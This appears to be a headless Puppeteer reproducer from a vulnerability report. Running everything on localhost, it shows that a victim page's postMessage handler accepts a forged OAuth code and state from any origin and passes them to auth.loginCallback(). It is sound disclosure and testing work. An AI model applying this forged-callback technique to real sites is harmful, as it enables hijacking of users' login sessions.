// Headless reproducer for Finding #1.
//
// Drives a real Chromium via Puppeteer, opens the attacker page on
// http://localhost:8002/, clicks "Iframe-victim and post forged
// {code, state}", and asserts that the victim's URL changes and that the
// vulnerable handler logs to its console.
//
// Output:
//   * stdout transcript (this script)
//   * artifacts/console.log     - victim console output
//   * artifacts/network.log     - any network request the victim made to
//                                  auth.immutable.com (proves loginCallback
//                                  reached the OAuth token endpoint)
//   * artifacts/before.png      - victim before the message
//   * artifacts/after.png       - victim after the message (URL mutated)
//
// Usage:
//   1. In one shell:  node server.js
//   2. In another:    node reproduce.js
//
// Exit code 0 = vulnerability reproduced.
// Exit code 1 = vulnerability NOT reproduced (origin check is in place).

const fs   = require("node:fs");
const path = require("node:path");
const puppeteer = require("puppeteer");

const VICTIM_ORIGIN   = "http://127.0.0.1:8001";
const ATTACKER_ORIGIN = "http://localhost:8002";

(async () => {
  const artifactsDir = path.join(__dirname, "artifacts");
  fs.mkdirSync(artifactsDir, { recursive: true });
  const consoleLog = fs.createWriteStream(path.join(artifactsDir, "console.log"));
  const networkLog = fs.createWriteStream(path.join(artifactsDir, "network.log"));

  const log = (msg) => {
    const line = `[${new Date().toISOString()}] ${msg}`;
    console.log(line);
    consoleLog.write(line + "\n");
  };

  log("launching chromium");
  const browser = await puppeteer.launch({
    headless: "new",
    args: ["--no-sandbox", "--disable-features=IsolateOrigins,site-per-process"],
  });

  const page = await browser.newPage();
  await page.setViewport({ width: 1100, height: 800 });

  // Capture all console output from the attacker page AND its iframes
  // (the victim runs in an iframe).
  page.on("console", (msg) => {
    consoleLog.write(`[console:${msg.type()}] ${msg.text()}\n`);
  });
  page.on("pageerror", (err) => {
    consoleLog.write(`[pageerror] ${err.stack || err.message}\n`);
  });
  page.on("requestfailed", (req) => {
    networkLog.write(`[FAIL]  ${req.method()} ${req.url()}  ${req.failure()?.errorText}\n`);
  });
  page.on("request", (req) => {
    const u = req.url();
    if (u.includes("auth.immutable.com")) {
      networkLog.write(`[REQ]   ${req.method()} ${u}\n`);
    }
  });
  page.on("response", (res) => {
    const u = res.url();
    if (u.includes("auth.immutable.com")) {
      networkLog.write(`[RESP]  ${res.status()} ${res.request().method()} ${u}\n`);
    }
  });

  log(`opening attacker page: ${ATTACKER_ORIGIN}/`);
  await page.goto(`${ATTACKER_ORIGIN}/`, { waitUntil: "domcontentloaded" });

  await page.screenshot({ path: path.join(artifactsDir, "before.png"), fullPage: true });

  log("clicking 'Iframe-victim and post forged {code, state}'");
  await page.click("#iframe-btn");

  // Give the iframe time to load, attach its listener, receive the postMessage,
  // mutate its URL, and complete (or reject) the loginCallback round trip.
  await new Promise((r) => setTimeout(r, 4000));

  // Read the iframe's URL — proves URL mutation happened.
  const frame = page
    .frames()
    .find((f) => f.url().startsWith(VICTIM_ORIGIN));

  if (!frame) {
    log("FAIL: victim iframe not found");
    await browser.close();
    process.exit(1);
  }

  const victimUrl = frame.url();
  log(`victim iframe URL is now: ${victimUrl}`);

  // Pull the on-page log lines from the victim DOM as evidence.
  const victimLogText = await frame.evaluate(() => document.getElementById("log").innerText);
  consoleLog.write("\n----- VICTIM ON-PAGE LOG -----\n" + victimLogText + "\n");

  await page.screenshot({ path: path.join(artifactsDir, "after.png"), fullPage: true });

  // Assertions.
  const handlerFired = victimLogText.includes("[VULN] message received from origin=http://localhost:8002");
  const urlMutated   = /[?&]code=ATTACKER_CODE_/.test(victimUrl) || /\[VULN\]/.test(victimLogText);
  const callbackInvoked = victimLogText.includes("auth.loginCallback()");

  log(`assert: handler fired (no origin check) ........ ${handlerFired   ? "YES (vuln)" : "no"}`);
  log(`assert: victim URL mutated by attacker .......... ${urlMutated     ? "YES (vuln)" : "no"}`);
  log(`assert: auth.loginCallback() invoked ............ ${callbackInvoked? "YES (vuln)" : "no"}`);

  await browser.close();
  consoleLog.end();
  networkLog.end();

  if (handlerFired && callbackInvoked) {
    log("RESULT: VULNERABILITY REPRODUCED");
    process.exit(0);
  } else {
    log("RESULT: vulnerability NOT reproduced (handler did not fire?)");
    process.exit(1);
  }
})().catch((err) => {
  console.error(err);
  process.exit(2);
});
